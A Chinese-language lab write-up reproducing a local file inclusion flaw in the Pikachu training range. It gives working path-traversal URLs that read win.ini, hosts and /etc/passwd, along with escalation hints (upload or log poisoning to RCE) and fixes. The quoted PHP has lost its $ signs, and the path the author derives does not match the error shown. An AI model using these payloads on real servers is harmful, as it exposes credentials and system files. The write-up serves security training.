# Pikachu File Inclusion (Local) 漏洞复现报告

## 1. 漏洞概述

| 项目 | 说明 |
| --- | --- |
| 漏洞类型 | 本地文件包含（LFI）—— 目录穿越读取任意文件 |
| 风险等级 | 高危（可读取系统敏感文件、包含恶意本地文件） |
| 影响范围 | 使用 `include()` 且未对用户输入做路径过滤的 PHP 应用 |

## 2. 环境说明

- **靶机**：Windows 10 + phpStudy（Apache 2.4 + PHP 5.2.17）
- **靶场**：Pikachu（`vul/fileinclude/fi_local.php`）
- **攻击机**：本机（浏览器）
- **辅助工具**：浏览器开发者工具（查看源码）

## 3. 漏洞原理分析

`fi_local.php` 的核心代码如下：

```
if(isset(_GET['submit']) &&_GET['filename']!=null){
filename=_GET['filename'];
include "include/$filename";
}
```

- 用户传入的 `filename` 参数直接被拼接到 `include/` 目录后，无任何白名单或过滤。
- 攻击者可以利用 `../` 目录穿越跳出 `include/` 目录，读取任意文件（如 `/etc/passwd`、`C:\Windows\win.ini`）。
- 若目标文件包含 PHP 代码，则会被执行，可能进一步导致 RCE。

## 4. 复现步骤

### 4.1 确认参数可控

访问靶场页面，选择任一球星提交，观察 URL 格式：

```
http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=file1.php&submit=提交查询
```

### 4.2 利用报错获取绝对路径

将 `filename` 改为一个不存在的文件名：

```
http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=3434sss&submit=提交查询
```

页面返回 Warning，提示：

```
Warning: include(include/3434sss): failed to open stream: No such file or directory in C:\phpstudy\phpstudy_pro\WWW\pikachu\vul\fileinclude\fi_local.php on line 23

Warning: include(): Failed opening 'include/3434sss' for inclusion (include_path='.;C:\php\pear') in C:\phpstudy\phpstudy_pro\WWW\pikachu\vul\fileinclude\fi_local.php on line 23
```

由此得知脚本绝对路径为 `D:\phpStudy\WWW\pikachu\vul\fileinclude\`，且包含时前缀为 `include/`。

### 4.3 目录穿越读取系统文件

#### 🅰️ Windows 环境

读取 `C:\Windows\win.ini`：

```
http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=../../../../../../Windows/win.ini&submit=提交查询
```

页面显示 win.ini 内容。

读 hosts 文件：

```
?filename=../../../../../../Windows/System32/drivers/etc/hosts&submit=提交查询
```

#### 🅱️ Linux 环境

读取 `/etc/passwd`：

```
http://127.0.0.1/pikachu/vul/fileinclude/fi_local.php?filename=../../../../../../etc/passwd&submit=提交查询
```

页面回显 passwd 文件内容。

## 5. 风险分析

- 攻击者可读取数据库配置文件（`config.php`）、系统敏感文件（`/etc/shadow`、`C:\boot.ini`）。
- 结合文件上传漏洞，可将恶意 PHP 文件上传至服务器，再通过 LFI 包含执行，实现 RCE。
- 日志文件包含（如 Apache access.log）也可用于注入恶意代码。

## 6. 修复建议

- **白名单校验**：只允许包含预定义的安全文件列表。
- **禁用目录穿越**：使用 `basename()` 函数或过滤 `../`、`..\` 及其 URL 编码变体。
- **配置 `open_basedir`**：在 `php.ini` 中限制 PHP 可访问的目录范围。
- **最小权限原则**：Web 进程用户不应拥有读取系统敏感文件的权限。

## 7. 排错记录

| 现象 | 原因 | 解决方法 |
|------|------|----------|
| `Warning: include(include/../../etc/passwd) failed` | `../` 层数不足，仍在网站目录内 | 根据报错路径计算所需层数，通常 5~7 级可到根目录 |
| 直接使用 `filename=/etc/passwd` 无效 | 代码拼成 `include//etc/passwd`，前导 `/` 被视为相对路径 | 必须使用 `../` 相对穿越，不要用绝对路径 |
| Windows 下 `C:/Windows/win.ini` 无效 | 拼成 `include/C:/Windows/win.ini` | 使用 `../../../../../../Windows/win.ini` 或 `C:/../../../../Windows/win.ini` |
| 页面空白无回显 | `open_basedir` 限制或 PHP 错误级别屏蔽 | 检查 `php.ini` 并临时注释 `open_basedir`，或查看 Apache 错误日志 |

## 8. 参考资料

- Pikachu 源码：`vul/fileinclude/fi_local.php`
- [OWASP File Inclusion](https://owasp.org/www-community/attacks/Path_Traversal)
- PHP `include()` 函数文档
- [Pikachu 靶场官方仓库](https://github.com/zhuifengshaonianhanlu/pikachu)